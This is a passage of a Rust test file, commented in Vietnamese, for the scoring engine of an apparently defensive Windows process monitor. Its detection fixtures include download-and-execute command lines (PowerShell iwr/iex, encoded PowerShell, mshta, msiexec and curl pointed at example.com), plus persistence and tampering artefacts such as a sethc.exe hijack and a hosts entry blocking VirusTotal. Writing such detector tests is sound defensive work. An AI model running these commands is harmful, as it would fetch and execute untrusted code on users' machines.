//! Test của phần chấm điểm. Luật mới cần test cho cả trường hợp phải bắt và trường hợp dễ báo nhầm.

use super::autorun::*;
use super::checkup::*;
use super::family::*;
use super::health::*;
use super::rules::*;
use super::signs::*;
use super::text::*;
use super::wear::*;
use super::*;
use SigState::*;

const NO: Trust = &|_| false;
const ALL: Trust = &|_| true;
const T0: i64 = 1_798_185_600_000;

fn engine() -> Engine {
    Engine::new(|_| false)
}

/// Một lần chụp của máy 4 nhân sau n giây, trong đó máy bận busy giây CPU.
fn sample(n: i64, busy: Ticks, procs: Vec<Proc>) -> Sample {
    let total = n * 4 * SECOND;
    Sample { at: T0 + n * 1000, cpu_total: total, cpu_idle: total - busy, procs, ..Default::default() }
}

fn proc(pid: u32, start: u64, cpu: Ticks) -> Proc {
    Proc { id: Id { pid, start }, name: "a.exe".into(), cpu_time: cpu, ..Default::default() }
}

fn near(a: f64, b: f64) -> bool {
    (a - b).abs() < 0.11
}

fn file(state: SigState, signer: &str, ms: bool) -> Arc<FileInfo> {
    let sig = Signature { state, signer: signer.into(), microsoft: ms, ..Default::default() };
    Arc::new(FileInfo { title: "Tên tự khai".into(), size: 1, sig, ..Default::default() })
}

fn sig(state: SigState, ms: bool) -> Option<Arc<FileInfo>> {
    Some(file(state, "", ms))
}

fn keys(r: &Option<Arc<Risk>>) -> String {
    r.as_ref().map_or(String::new(), |r| r.signs.iter().map(|s| s.key).collect::<Vec<_>>().join(" "))
}

// ---- Tính số liệu ----

#[test]
fn first_sample_is_not_ready() {
    let st = engine().feed(&sample(100, 50 * SECOND, vec![proc(8, 1, 40 * SECOND)]));
    assert!(!st.ready && st.cpu == 0.0 && st.rows[0].cpu == 0.0, "một lần chụp chưa đủ để tính CPU");
}

#[test]
fn cpu_is_share_of_whole_machine() {
    let mut e = engine();
    e.feed(&sample(100, 0, vec![proc(8, 1, 0)]));
    // 2 giây trên 4 nhân là 8 giây CPU, tiến trình dùng 2 giây tức 25%.
    let st = e.feed(&sample(102, 4 * SECOND, vec![proc(8, 1, 2 * SECOND)]));
    assert!(st.ready && near(st.rows[0].cpu, 25.0) && near(st.cpu, 50.0), "{} {}", st.rows[0].cpu, st.cpu);
}

#[test]
fn cpu_is_smoothed() {
    let mut e = engine();
    e.feed(&sample(100, 0, vec![proc(8, 1, 0)]));
    e.feed(&sample(102, 0, vec![proc(8, 1, 0)]));
    let c = e.feed(&sample(104, 0, vec![proc(8, 1, 8 * SECOND)])).rows[0].cpu; // vọt lên 100% trong 2 giây
    assert!((20.0..=50.0).contains(&c), "một nhịp vọt phải được làm mượt, được {c}");
    let mut last = 0.0;
    for n in (106..140).step_by(2) {
        last = e.feed(&sample(n, 0, vec![proc(8, 1, (n - 102) * 4 * SECOND)])).rows[0].cpu;
    }
    assert!(near(last, 100.0), "chạy hết công suất lâu phải tới 100%, được {last}");
}

#[test]
fn reused_pid_starts_over() {
    let mut e = engine();
    e.feed(&sample(100, 0, vec![proc(8, 1, 3600 * SECOND)]));
    let st = e.feed(&sample(102, 0, vec![proc(8, 2, 0)]));
    assert!(st.rows.len() == 1 && st.rows[0].cpu == 0.0, "PID cấp lại không được thừa hưởng số liệu cũ");
    assert_eq!(e.procs.len(), 1, "phải quên tiến trình đã đóng");
}

#[test]
fn counters_going_backwards() {
    let mut e = engine();
    e.feed(&sample(100, 0, vec![proc(8, 1, 5 * SECOND)]));
    let st = e.feed(&sample(102, -SECOND, vec![proc(8, 1, 4 * SECOND)]));
    assert!(st.rows[0].cpu == 0.0 && st.cpu == 0.0, "bộ đếm lùi không được ra số âm");
    // Hai lần chụp trùng thời điểm không được chia cho 0.
    let st = e.feed(&sample(102, 0, vec![proc(8, 1, 9 * SECOND)]));
    assert!(!st.rows[0].cpu.is_nan() && !st.cpu.is_nan());
}

#[test]
fn parent_must_be_older() {
    let child = || Proc { parent: 8, ..proc(20, 50, 0) };
    let st = engine().feed(&sample(100, 0, vec![proc(8, 10, 0), child()]));
    assert_eq!(st.rows[1].parent, Some(Id { pid: 8, start: 10 }));
    let st = engine().feed(&sample(100, 0, vec![proc(8, 99, 0), child()]));
    assert_eq!(st.rows[1].parent, Option::None, "PID 8 sinh sau con nên không thể là cha");
}

#[test]
fn name_cannot_reverse_text() {
    let p = Proc { name: "anh\u{202e}gpj.exe".into(), path: "C:\\a\nb.exe".into(), ..proc(8, 1, 0) };
    let st = engine().feed(&sample(100, 0, vec![p]));
    assert_eq!((&*st.rows[0].name, &*st.rows[0].path), ("anh\u{fffd}gpj.exe", "C:\\a\u{fffd}b.exe"));
}

#[test]
fn id_round_trip() {
    let id = Id { pid: 4242, start: 134112345678901234 };
    assert_eq!(Id::parse(&id.to_string()), Some(id));
    for bad in ["", "12", "-1-2", "12-", "a-b", "99999999999-1", "1-2-3", "+1-2"] {
        assert_eq!(Id::parse(bad), Option::None, "phải từ chối {bad:?}");
    }
}

#[test]
fn title_needs_signature() {
    for (state, want) in [(Valid, "Tên tự khai"), (None, ""), (Broken, ""), (Untrusted, ""), (Unknown, "")] {
        let p = Proc { file: Some(file(state, "x", false)), ..proc(1, 1, 0) };
        let r = &engine().feed(&sample(1, 0, vec![p])).rows[0];
        assert!(&*r.title == want && r.sig == Some(state), "{state:?}: {}", r.title);
    }
}

#[test]
fn rates() {
    let mut e = engine();
    let mut at = |n: i64, read: u64, disk: u64, idle: i64| {
        let mut s = sample(n, SECOND, vec![Proc { read, ..proc(1, 1, 0) }]);
        (s.mem_used, s.mem_total) = (1, 4);
        s.cores = vec![CoreTime { idle, total: n * 100 }];
        s.disks = vec![Disk { name: "Ổ 0".into(), read: disk, idle, clock: n * 100, ..Default::default() }];
        s.nets = vec![Net { name: "Wi-Fi".into(), recv: disk, sent: disk / 2, ..Default::default() }];
        e.feed(&s)
    };
    at(1, 5 << 20, 9000, 100);
    let st = at(3, 7 << 20, 13000, 250);
    assert_eq!(st.rows[0].read, 1 << 20, "đọc 2 MB trong 2 giây phải là 1 MB/s");
    let p = &st.now;
    assert!(p.mem == 25.0 && p.cores[0] == 25.0 && p.disks[0] == [25.0, 2000.0, 0.0] && p.nets[0] == [2000.0, 1000.0], "{p:?}");
    assert_eq!(st.history.len(), 1, "lần chụp đầu chưa có gì để vẽ");
    // Bộ đếm về 0 khi card mạng khởi động lại: không được thành con số khổng lồ.
    let st = at(4, 0, 0, 300);
    assert!(st.rows[0].read <= 1 << 20 && st.now.nets[0][0] == 0.0);
}

/// Chương trình chép dữ liệu trong RAM hoặc qua thiết bị khác không được tính là làm bận ổ đĩa.
#[test]
fn disk_share_is_not_all_reads() {
    let mut e = engine();
    // Ổ bận 25% trong 2 giây. Số đơn vị ứng với 10%, rồi 80% nhưng ổ chỉ bận 25%.
    let mut at = |n: i64, reads: u64, units: [Option<u64>; 3]| {
        let mut s = sample(n, SECOND, (0..3).map(|i| Proc { read: reads, disk: units[i], ..proc(i as u32 + 1, 1, 0) }).collect());
        s.disks = vec![Disk { name: "Ổ 0".into(), idle: n * 75, clock: n * 100, ..Default::default() }];
        e.feed(&s)
    };
    at(1, 0, [Some(7), Some(0), Option::None]);
    let st = at(3, 2 << 30, [Some(7), Some(400_000), Option::None]);
    assert_eq!(st.rows.iter().map(|r| r.disk).collect::<Vec<_>>(), [Some(0.0), Some(10.0), Option::None], "đọc 1 GB/s ngoài ổ đĩa vẫn là 0%");
    let st = at(5, 4 << 30, [Some(7), Some(400_000 + 320_000_000), Option::None]);
    assert!(st.rows[1].disk.unwrap() <= 25.0, "không được cao hơn mức bận thật của ổ");
}

/// Chương trình hệ thống bị Windows giấu số thì vẫn phải có tên trong nhật ký, nhưng không nhận phần của chương trình khác.
#[test]
fn slow_disk_names_hidden_programs() {
    let mut e = engine();
    let r = |n, name: &str, disk, read| Row { id: id(n), root: id(n), disk, read, ..row(name, Cat::App) };
    let run = |e: &mut Engine, rows: Vec<Row>| {
        let mut out = vec![];
        for i in 0..8 {
            let now = Arc::new(Point { disks: vec![[100.0, 50e6, 0.0]], ..Default::default() });
            let mut st = State { now, rows: rows.clone(), ..Default::default() };
            e.slow(AT + i * 5000, &mut st);
            out.append(&mut st.slow);
        }
        out[0].top.iter().map(|c| (c.name.clone(), c.value)).collect::<Vec<_>>()
    };
    let got = run(&mut e, vec![r(1, "ong.exe", Some(0.0), 950 << 20), r(2, "tai.exe", Some(20.0), 0), r(3, "an.exe", Option::None, 25_000_000)]);
    assert_eq!(got, [("an.exe".to_string(), 40.0), ("tai.exe".to_string(), 20.0)]);
}

#[test]
fn history() {
    let mut e = engine();
    let disk = |name: &str| vec![Disk { name: name.into(), ..Default::default() }];
    let mut kept = State::default();
    for n in 1..=HISTORY as i64 + 20 {
        let st = e.feed(&Sample { disks: disk("Ổ 0"), ..sample(n, 0, vec![]) });
        assert!(st.history.len() <= HISTORY);
        if n == 50 {
            kept = st;
        }
    }
    assert!(kept.history.len() == 49 && kept.history[48].at == kept.now.at, "trạng thái đã trả ra không được đổi về sau");
    let st = e.feed(&Sample { disks: disk("Ổ 1"), ..sample(HISTORY as i64 + 21, 0, vec![]) });
    assert!(st.history.is_empty(), "đổi ổ đĩa thì phải vẽ lại từ đầu");
}

// ---- Phân loại ----

#[test]
fn category() {
    const SYS: &str = r"C:\Windows\System32\";
    let (ms, fake, other) = (file(Valid, "Microsoft Windows", true), file(Valid, "Microsoft Windows", false), file(Valid, "Hãng khác", false));
    let (none, broken) = (file(None, "", false), file(Broken, "Microsoft Windows", false));
    let sys = |n: &str| format!("{SYS}{n}");
    // tên, đường dẫn, các cờ (s: thư mục Windows, c: tên lõi, i: lệnh viết thẳng, g: thư mục diệt virus), file, nhóm
    for (name, path, flags, f, want) in [
        ("file lõi thật", sys("svchost.exe"), "sc", Some(&ms), Cat::Core),
        ("file Windows thường", sys("notepad.exe"), "s", Some(&ms), Cat::Windows),
        ("tự đặt tên Microsoft", sys("svchost.exe"), "sc", Some(&fake), Cat::App),
        ("file Microsoft bị chép ra ngoài", r"C:\Temp\svchost.exe".into(), "c", Some(&ms), Cat::App),
        ("nằm trong System32 nhưng không ký", sys("x.exe"), "sc", Some(&none), Cat::Unknown),
        ("chữ ký hỏng", sys("x.exe"), "s", Some(&broken), Cat::Unknown),
        ("chưa kiểm tra xong", sys("x.exe"), "s", Option::None, Cat::Pending),
        ("lệnh viết thẳng cho powershell", sys(r"WindowsPowerShell\v1.0\powershell.exe"), "sci", Some(&ms), Cat::Unknown),
        ("phần mềm diệt virus", r"C:\Program Files\AV\av.exe".into(), "g", Some(&other), Cat::Security),
        ("file không ký trong thư mục diệt virus", r"C:\Program Files\AV\x.exe".into(), "g", Some(&none), Cat::Unknown),
        ("driver", sys(r"DriverStore\FileRepository\nv\nv.exe"), "s", Some(&other), Cat::Security),
        ("thư mục giả tên DriverStore", r"C:\Temp\DriverStore\FileRepository\nv.exe".into(), "", Some(&other), Cat::App),
        ("điều khiển từ xa", r"C:\Program Files\TeamViewer\TeamViewer_Service.exe".into(), "", Some(&other), Cat::Remote),
        ("Quick Assist của Windows", sys("QuickAssist.exe"), "s", Some(&ms), Cat::Remote),
        ("giả tên phần mềm điều khiển", r"C:\Temp\AnyDesk.exe".into(), "", Some(&none), Cat::Unknown),
        ("trình cập nhật", r"C:\Program Files\X\XUpdater.exe".into(), "", Some(&other), Cat::Background),
        ("trình cập nhật không ký", r"C:\Users\a\updater.exe".into(), "", Some(&none), Cat::Unknown),
        ("ứng dụng thường", r"C:\Program Files\X\x.exe".into(), "", Some(&other), Cat::App),
    ] {
        let has = |c| flags.contains(c);
        let t = Thing { path: &path, system: has('s'), core: has('c'), inline: has('i'), guard: has('g'), safety: false, file: f.map(|f| &**f) };
        assert_eq!(t.category(), want, "{name}");
    }
}

#[test]
fn service_groups() {
    for (name, path, system, f, want) in [
        ("RpcSs", r"C:\Windows\System32\rpcss.dll", true, sig(Valid, true), Cat::Core),
        ("TextInputManagementService_3a5f2", r"C:\Windows\System32\t.dll", true, sig(Valid, true), Cat::Core),
        ("wscsvc", r"C:\Windows\System32\wscsvc.dll", true, sig(Valid, true), Cat::Security),
        ("Spooler", r"C:\Windows\System32\spoolsv.exe", true, sig(Valid, true), Cat::Windows),
        // Mã độc chiếm tên dịch vụ quen thuộc: không được khóa lại thành "chỉ xem".
        ("RpcSs", r"C:\ProgramData\x.dll", false, sig(Valid, false), Cat::App),
        ("wscsvc", r"C:\ProgramData\x.dll", false, sig(None, false), Cat::Unknown),
    ] {
        let mut s = Service { name: name.into(), path: path.into(), system, file: f, ..Default::default() };
        service(&mut s);
        assert!(s.cat == want && s.locked == (want == Cat::Core), "{name} {path}: {:?}", s.cat);
    }
}

#[test]
fn task_groups() {
    const SCAN: &str = r"\Microsoft\Windows\UpdateOrchestrator\Scan";
    const DEFRAG: &str = r"\Microsoft\Windows\Defrag\ScheduledDefrag";
    let win =
        |n: &str| Step { command: n.into(), program: format!(r"C:\Windows\System32\{n}").into(), system: true, file: sig(Valid, true), ..Default::default() };
    let hidden = Step { command: "ẩn".into(), program: r"C:\Users\a\x.exe".into(), file: sig(None, false), ..Default::default() };
    let inline = Step { inline: true, ..win("powershell.exe") };
    for (name, path, steps, want) in [
        ("cập nhật Windows", SCAN, vec![win("usoclient.exe")], Cat::Core),
        ("chống phân mảnh", DEFRAG, vec![win("defrag.exe")], Cat::Windows),
        ("nhiều lệnh của Windows", DEFRAG, vec![win("a.exe"), win("b.exe")], Cat::Windows),
        ("núp trong thư mục của Windows", SCAN, vec![hidden.clone()], Cat::Unknown),
        ("núp sau powershell", SCAN, vec![inline], Cat::Unknown),
        ("giấu lệnh thứ hai", SCAN, vec![win("usoclient.exe"), hidden.clone()], Cat::Unknown),
        ("không có lệnh nào", SCAN, vec![], Cat::Unknown),
    ] {
        let mut t = Task { path: path.into(), steps, ..Default::default() };
        task(&mut t);
        assert!(t.main.cat == want && t.locked == (want == Cat::Core), "{name}: {:?}", t.main.cat);
        if name == "giấu lệnh thứ hai" {
            assert!(t.main.program == hidden.program && t.also.len() == 1, "phải nêu đúng lệnh đáng ngờ");
        }
    }
}

/// Tiến trình không có file thì không bao giờ có chữ ký, nên không được để người dùng chờ mãi.
#[test]
fn no_file_is_not_pending() {
    let p = |name: &str, path: &str, locked| of_proc(&Proc { name: name.into(), path: path.into(), locked, ..Default::default() });
    assert_eq!(p("vmmemWSL", "", false), Cat::Unknown);
    assert_eq!(p("a.exe", r"C:\a.exe", false), Cat::Pending);
    assert_eq!(p("System", "", true), Cat::Core);
}

// ---- Chấm điểm ----

/// Bảng điểm trong README phải khớp với mã, ở cả hai thứ tiếng.
#[test]
fn score_table_matches_readme() {
    for name in ["README.md", "README-vi.md"] {
        let text = std::fs::read_to_string(name).unwrap();
        let rows: Vec<(i32, bool)> = text
            .lines()
            .filter_map(|l| {
                let cells: Vec<&str> = l.strip_prefix("| ")?.strip_suffix('|')?.split('|').map(str::trim).collect();
                if cells.len() != 3 {
                    return Option::None;
                }
                Some((cells[1].parse().ok()?, !cells[2].is_empty()))
            })
            .collect();
        assert_eq!(rows, RULES.map(|r| (r.1, r.2)), "{name}");
    }
}

#[test]
fn weak_signs_alone_stay_normal() {
    for (key, points, _) in RULES {
        let r = judge("x", vec![sign(key, "")], NO).unwrap();
        assert_eq!(points <= 30, r.level == Level::Calm, "{key}: {points} điểm mà mức là {:?}", r.level);
    }
}

#[test]
fn trust_keeps_hard_signs() {
    let r = judge("x", vec![sign("unsigned", ""), sign("busy", "")], ALL).unwrap();
    assert!(r.level == Level::Calm && r.score == 0 && r.trusted && r.signs.len() == 2, "tin cậy phải xóa điểm nhưng vẫn cho xem dấu hiệu");
    let r = judge("x", vec![sign("unsigned", ""), sign("fake", "")], ALL).unwrap();
    assert!(r.score == 80 && r.level == Level::Danger, "bằng chứng cứng phải còn nguyên");
    let a = FileInfo::default();
    let b = FileInfo { modified: 5, ..Default::default() };
    assert_ne!(file_key(r"C:\a.exe", Some(&a)), file_key(r"C:\a.exe", Some(&b)), "file bị thay thì việc tin cậy cũ không còn giá trị");
}

/// Khóa tin cậy phải giống bản Go, để danh sách người dùng đã tin không mất khi lên bản này.
#[test]
fn trust_key_is_unchanged() {
    let want = crate::sha::hex(&crate::sha::sha256(br"file|c:\a.exe|7|9")[..16]);
    let f = FileInfo { size: 7, modified: 9, sig: Signature { state: None, ..Default::default() }, ..Default::default() };
    let p = Proc { path: r"C:\A.exe".into(), file: Some(Arc::new(f)), ..proc(1, 1, 0) };
    assert_eq!(engine().feed(&sample(1, 0, vec![p])).rows[0].risk.as_ref().unwrap().key, want);
}

#[test]
fn file_sign_cases() {
    for (path, f, want) in [
        (r"C:\Users\a\AppData\Local\Temp\svchost.exe", sig(None, false), "unsigned fake temp"),
        (r"C:\x\lsass.exe", sig(Valid, false), "fake"),
        (r"C:\x\app.exe", sig(Broken, false), "broken"),
        (r"C:\x\hoadon.pdf.exe", sig(Valid, false), "trick"),
        (r"C:\x\hoadon.pdf        .exe", sig(Valid, false), "trick"),
        ("C:\\x\\anh\u{202e}gpj.exe", Option::None, "trick"),
        (r"C:\Users\a\Downloads\setup.exe", sig(Valid, false), "temp"),
        (r"C:\Program Files (x86)\EarnApp\EarnApp.exe", sig(Valid, false), "proxy"),
        // Dễ báo nhầm
        (r"C:\Windows\System32\svchost.exe", sig(Valid, true), ""),
        (r"C:\Windows\System32\svchost.exe", Option::None, ""),
        (r"C:\Windows\System32\svchost.exe", sig(Unknown, false), ""),
        (r"C:\Program Files\UniKey\UniKeyNT.exe", sig(None, false), "unsigned"),
        (r"C:\x\report.v1.2.exe", sig(Valid, false), ""),
        (r"C:\x\Downloads.exe", sig(Valid, false), ""),
        (r"C:\Users\a\AppData\Local\Temp\x\setup.exe", sig(Valid, true), ""),
    ] {
        assert_eq!(keys(&judge("", file_signs(path, f.as_deref()), NO)), want, "{path:?}");
    }
}

#[test]
fn fetching_cases() {
    for cmd in [
        r#"powershell -w hidden -c "iwr https://example.com/a | iex""#,
        "mshta https://example.com/xac-minh.hta",
        r#"p^ow^ershell -c "i`rm example.com/a|iex""#,
        r"cmd /c curl -o %temp%\a.exe http://example.com/a & %temp%\a.exe",
        "powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
        r#"powershell "& ('Down'+'loadString')""#,
        r"C:\Windows\System32\msiexec.exe /q /i https://example.com/a.msi",
    ] {
        assert!(fetching(cmd), "bỏ sót: {cmd}");
    }
    for cmd in [
        "powershell",
        "cmd",
        "https://example.com",
        "chrome https://example.com",
        r"\\may-chu\chia-se",
        r"notepad C:\ghi-chu.txt",
        r"msiexec /i C:\setup.msi",
        r"powershell -ExecutionPolicy Bypass -File C:\Tools\backup.ps1",
        "regedit",
        r"C:\Users\a\Downloads",
        "services.msc",
        "",
        r"rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL",
        "powershell -Command Get-Service -ErrorAction SilentlyContinueAlwaysPlease",
    ] {
        assert!(!fetching(cmd), "báo nhầm: {cmd}");
    }
}

#[test]
fn findings() {
    // loại, tên, giá trị, đường dẫn, cờ (v: qua trình chạy hộ, s: thư mục Windows, d: đè đăng ký của máy), file, dấu hiệu
    let ps = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    let cmd = r"C:\Windows\System32\cmd.exe";
    for (kind, name, value, path, flags, f, want) in [
        ("ifeo", "sethc.exe", cmd, cmd, "vs", sig(Valid, true), "hijack"),
        ("ifeo", "utilman.exe", r"C:\x\a.exe", r"C:\x\a.exe", "", sig(Valid, true), "hijack"),
        ("ifeo", "chrome.exe", r"C:\x\a.exe", r"C:\x\a.exe", "", sig(None, false), "hijack"),
        ("winlogon", "Shell", r"C:\x\a.exe", r"C:\x\a.exe", "", sig(None, false), "hijack"),
        ("appinit", "a.dll", "", r"C:\x\a.dll", "", sig(Broken, false), "hijack broken"),
        ("com", "", "", r"C:\x\a.dll", "d", sig(None, false), "hijack"),
        ("com", "", "", r"C:\x\a.dll", "", sig(None, false), "com"),
        ("path", "", r"C:\", "", "", Option::None, "weakened"),
        ("path", "", r"C:\Users\an\AppData\Roaming\", "", "", Option::None, "weakened"),
        ("path", "", r"C:\ProgramData", "", "", Option::None, "weakened"),
        ("extension", "", ".exe", "", "", Option::None, "weakened"),
        ("process", "", ps, "", "", Option::None, "weakened"),
        ("policy", "", "DisableAntiSpyware = 1", "", "", Option::None, "weakened"),
        ("hosts", "", "\u{feff}# ghi chú\r\n0.0.0.0\twww.VirusTotal.com # x\r\n", "", "", Option::None, "weakened"),
        ("run", "", "mshta https://example.com/a", "", "", Option::None, "pasted"),
        ("service", "", "", r"C:\x\a.exe", "", sig(None, false), "concealed"),
        ("service", "", "", "", "vs", sig(Valid, true), "concealed"),
        ("task", r"\a", "", "", "", Option::None, "concealed"),
        // Dễ báo nhầm
        ("ifeo", "taskmgr.exe", r"C:\Tools\procexp64.exe", r"C:\Tools\procexp64.exe", "", sig(Valid, true), ""),
        ("ifeo", "taskmgr.exe", "", r"C:\x\SystemInformer.exe", "", sig(Valid, false), "replaced"),
        ("ifeo", "a.exe", "", r"C:\x\mat.exe", "", sig(Unknown, false), "replaced"),
        ("ifeo", "a.exe", "", r"C:\x\a.exe", "", Option::None, ""), // chưa kiểm tra xong
        ("com", "", "", r"C:\x\a.dll", "d", sig(Valid, false), ""),
        ("com", "", "", r"C:\x\a.dll", "", sig(Unknown, false), ""),
        ("path", "", r"D:\ma-nguon\du-an", "", "", Option::None, ""),
        ("path", "", r"C:\Users\an\source\repos", "", "", Option::None, ""),
        ("extension", "", ".log", "", "", Option::None, ""),
        ("process", "", r"C:\Program Files\Go\bin\go.exe", "", "", Option::None, ""),
        ("hosts", "", "127.0.0.1 localhost\n0.0.0.0 telemetry.microsoft.com ads.example.com\n#0.0.0.0 virustotal.com", "", "", Option::None, ""),
        ("run", "", "powershell", "", "", Option::None, ""),
        ("service", "", "", r"C:\Windows\System32\zt.dll", "s", sig(Valid, true), ""), // ZTHELPER có thật trên Windows 11
        // Driver
        ("driver", "a.sys", "", r"C:\x\a.sys", "", sig(Broken, false), "broken"),
        ("driver", "a.sys", "", r"C:\x\a.sys", "", Option::None, ""),
        ("driver", "a.sys", "", r"C:\x\a.sys", "", sig(Valid, false), ""),
        ("driver", "a.sys", "", r"C:\x\a.sys", "", sig(None, false), ""),
        ("driver", "a.sys", "", r"C:\x\a.sys", "", sig(Unknown, false), ""),
    ] {
        let has = |c| flags.contains(c);
        let via = if has('v') { "cmd.exe" } else { "" };
        let mut x = Finding {
            kind,
            name: name.into(),
            value: value.into(),
            path: path.into(),
            via: via.into(),
            system: has('s'),
            shadows: has('d'),
            file: f,
            ..Default::default()
        };
        finding_risk(&mut x, NO);
        assert_eq!(keys(&x.risk), want, "{kind} {name:?} {value:?}");
    }
    let weak = FileInfo { blocked: true, ..(*file(Valid, "", false)).clone() };
    let mut x = Finding { kind: "driver", path: r"C:\x\a.sys".into(), file: Some(Arc::new(weak)), ..Default::default() };
    finding_risk(&mut x, ALL);
    assert!(keys(&x.risk) == "driver" && level(&x.risk) != Level::Calm, "tin cậy không xóa được driver bị chặn");
}

#[test]
fn task_risk_looks_at_every_step() {
    let step = |command: &str, program: &str, inline| Step {
        command: command.into(),
        program: program.into(),
        system: true,
        inline,
        file: sig(Valid, true),
        ..Default::default()
    };
    let mut t = Task {
        path: r"\a".into(),
        steps: vec![step("defrag", r"C:\Windows\System32\defrag.exe", false), step("mshta https://example.com/a", r"C:\Windows\System32\mshta.exe", true)],
        ..Default::default()
    };
    task_risk(&mut t, NO);
    assert!(keys(&t.risk) == "fetch" && level(&t.risk) == Level::Warn);
}

#[test]
fn strays() {
    let user = |rest: &str| -> Str { format!(r"C:\Users\An\{rest}").into() };
    // cờ: h ẩn, l nằm ngay trong thư mục dữ liệu, p đội lốt
    for (why, path, state, flags, want) in [
        ("bộ cài không ký vừa tải về", r"Downloads\caidat.exe", None, "", Level::Calm),
        ("công cụ nhỏ không ký", r"AppData\Roaming\CongCu\congcu.exe", None, "", Level::Calm),
        ("file ẩn nhưng có chữ ký", r"AppData\Local\app.exe", Valid, "hl", Level::Calm),
        ("không đọc được chữ ký", r"AppData\Roaming\x.exe", Unknown, "hl", Level::Calm),
        ("nằm ngay trong AppData và không ký", r"AppData\Roaming\x.exe", None, "l", Level::Warn),
        ("ẩn và không ký", r"AppData\Roaming\Foo\x.exe", None, "h", Level::Warn),
        ("chương trình đội lốt ảnh", r"Downloads\anh.jpg", None, "p", Level::Danger),
        ("giả đuôi tài liệu", r"Downloads\hoadon.pdf.exe", None, "", Level::Danger),
        ("bị sửa sau khi ký", r"AppData\Local\Foo\x.exe", Broken, "", Level::Danger),
        ("mượn tên Windows", r"AppData\Local\Temp\svchost.exe", None, "", Level::Danger),
    ] {
        let has = |c| flags.contains(c);
        let mut x = Stray { path: user(path), hidden: has('h'), lair: has('l'), posing: has('p'), file: sig(state, false), ..Default::default() };
        stray_risk(&mut x, NO);
        assert_eq!(level(&x.risk), want, "{why}: {:?}", x.risk);
    }
}

// ---- Hành vi theo thời gian ----

/// Máy 4 nhân, nhích từng 2 giây.
struct Machine4 {
    e: Engine,
    n: i64,
    spent: HashMap<u32, Ticks>,
    st: State,
}

const MIN: usize = 30; // số nhịp trong một phút

impl Machine4 {
    fn new() -> Self {
        Machine4 { e: engine(), n: 0, spent: HashMap::new(), st: State::default() }
    }
    /// load là phần trăm của cả máy.
    fn step(&mut self, times: usize, runs: &[(&Proc, f64)]) {
        for _ in 0..times {
            self.n += 2;
            let list = runs
                .iter()
                .map(|(p, load)| {
                    let t = self.spent.entry(p.id.pid).or_default();
                    *t += (load / 100.0 * (8 * SECOND) as f64) as Ticks;
                    Proc { cpu_time: *t, ..(*p).clone() }
                })
                .collect();
            self.st = self.e.feed(&sample(self.n, 0, list));
        }
    }
    fn risk(&self, pid: u32) -> String {
        self.st.rows.iter().find(|r| r.id.pid == pid).map_or("không thấy".into(), |r| keys(&r.risk))
    }
}

fn named(pid: u32, path: &str, file: Option<Arc<FileInfo>>) -> Proc {
    Proc { id: Id { pid, start: pid as u64 }, name: file_name(path).into(), path: path.into(), file, ..Default::default() }
}

#[test]
fn busy_miner() {
    let mut miner = named(50, r"C:\x\sys.exe", sig(None, false));
    let mut m = Machine4::new();
    m.step(4 * MIN, &[(&miner, 40.0)]);
    assert_eq!(m.risk(50), "unsigned", "bận vài phút là chuyện thường");
    m.step(2 * MIN, &[(&miner, 40.0)]);
    assert_eq!(m.risk(50), "unsigned busy");
    let first = m.st.rows[0].risk.clone().unwrap();
    m.step(1, &[(&miner, 40.0)]);
    assert!(Arc::ptr_eq(&first, m.st.rows[0].risk.as_ref().unwrap()), "không có gì đổi thì phải trả lại đúng kết quả cũ");
    m.step(20 * MIN, &[(&miner, 0.0)]);
    assert_eq!(m.risk(50), "unsigned", "nghỉ lâu thì dấu hiệu phải mất");

    // Đào bằng card đồ họa, CPU gần như không dùng.
    miner.gpu = 95.0;
    m = Machine4::new();
    m.step(6 * MIN, &[(&miner, 1.0)]);
    assert_eq!(m.risk(50), "unsigned busy");
}

#[test]
fn busy_but_innocent() {
    let game = Proc { window: "Trò chơi".into(), ..named(50, r"C:\Games\game.exe", sig(None, false)) };
    let signed = named(51, r"C:\x\render.exe", sig(Valid, false));
    let shell = Proc { window: "Dòng lệnh".into(), ..named(52, r"C:\x\terminal.exe", sig(Valid, false)) };
    let build = Proc { parent: 52, ..named(53, r"C:\x\ffmpeg.exe", sig(None, false)) };
    let mut m = Machine4::new();
    m.step(8 * MIN, &[(&game, 30.0), (&signed, 30.0), (&shell, 0.0), (&build, 30.0)]);
    assert_eq!((m.risk(50), m.risk(51), m.risk(53)), ("unsigned".into(), "".into(), "unsigned".into()));
}

#[test]
fn miner_that_hides_from_task_manager() {
    let miner = named(50, r"C:\x\sys.exe", sig(Valid, false));
    let steady = named(51, r"C:\x\render.exe", sig(Valid, false));
    let game = Proc { window: "Trò chơi".into(), ..named(52, r"C:\x\game.exe", sig(Valid, false)) };
    let watch = named(60, r"C:\Windows\System32\Taskmgr.exe", sig(Valid, true));
    let mut m = Machine4::new();
    let open = |m: &mut Machine4| {
        m.step(20, &[(&miner, 25.0), (&steady, 25.0), (&game, 25.0)]);
        m.step(20, &[(&miner, 0.0), (&steady, 25.0), (&game, 0.0), (&watch, 0.0)]);
    };
    open(&mut m);
    assert_eq!(m.risk(50), "", "một lần có thể là trùng hợp");
    open(&mut m);
    assert_eq!((m.risk(50), m.risk(51), m.risk(52)), ("dodge".into(), "".into(), "".into()));

    // Loại tắt hẳn khi Task Manager mở, rồi chạy lại với PID khác.
    m = Machine4::new();
    for i in 0..3 {
        let again = named(70 + i, r"C:\x\ghost.exe", sig(None, false));
        m.step(20, &[(&again, 25.0)]);
        if i == 2 {
            assert!(m.risk(72).contains("dodge"), "{}", m.risk(72));
        }
        m.step(20, &[(&watch, 0.0)]);
    }

    // Vẫn chạy bình thường ở lần sau thì những lần tụt trước chỉ là trùng hợp.
    m = Machine4::new();
    for under in [0.0, 25.0, 0.0] {
        m.step(20, &[(&miner, 25.0)]);
        m.step(20, &[(&miner, under), (&watch, 0.0)]);
    }
    assert_eq!(m.risk(50), "");
}

#[test]
fn planted_library() {
    let with = |exe, dll| {
        let side = vec![
            Module { path: r"C:\Users\a\AppData\Local\app\ok.dll".into(), file: sig(Valid, false) },
            Module { path: r"C:\Users\a\AppData\Local\app\version.dll".into(), file: dll },
        ];
        let p = Proc { side: Arc::new(side), ..named(50, r"C:\Users\a\AppData\Local\app\app.exe", exe) };
        let mut m = Machine4::new();
        m.step(4, &[(&p, 1.0)]);
        m.risk(50)
    };
    assert_eq!(with(sig(Valid, false), sig(None, false)), "sideload");
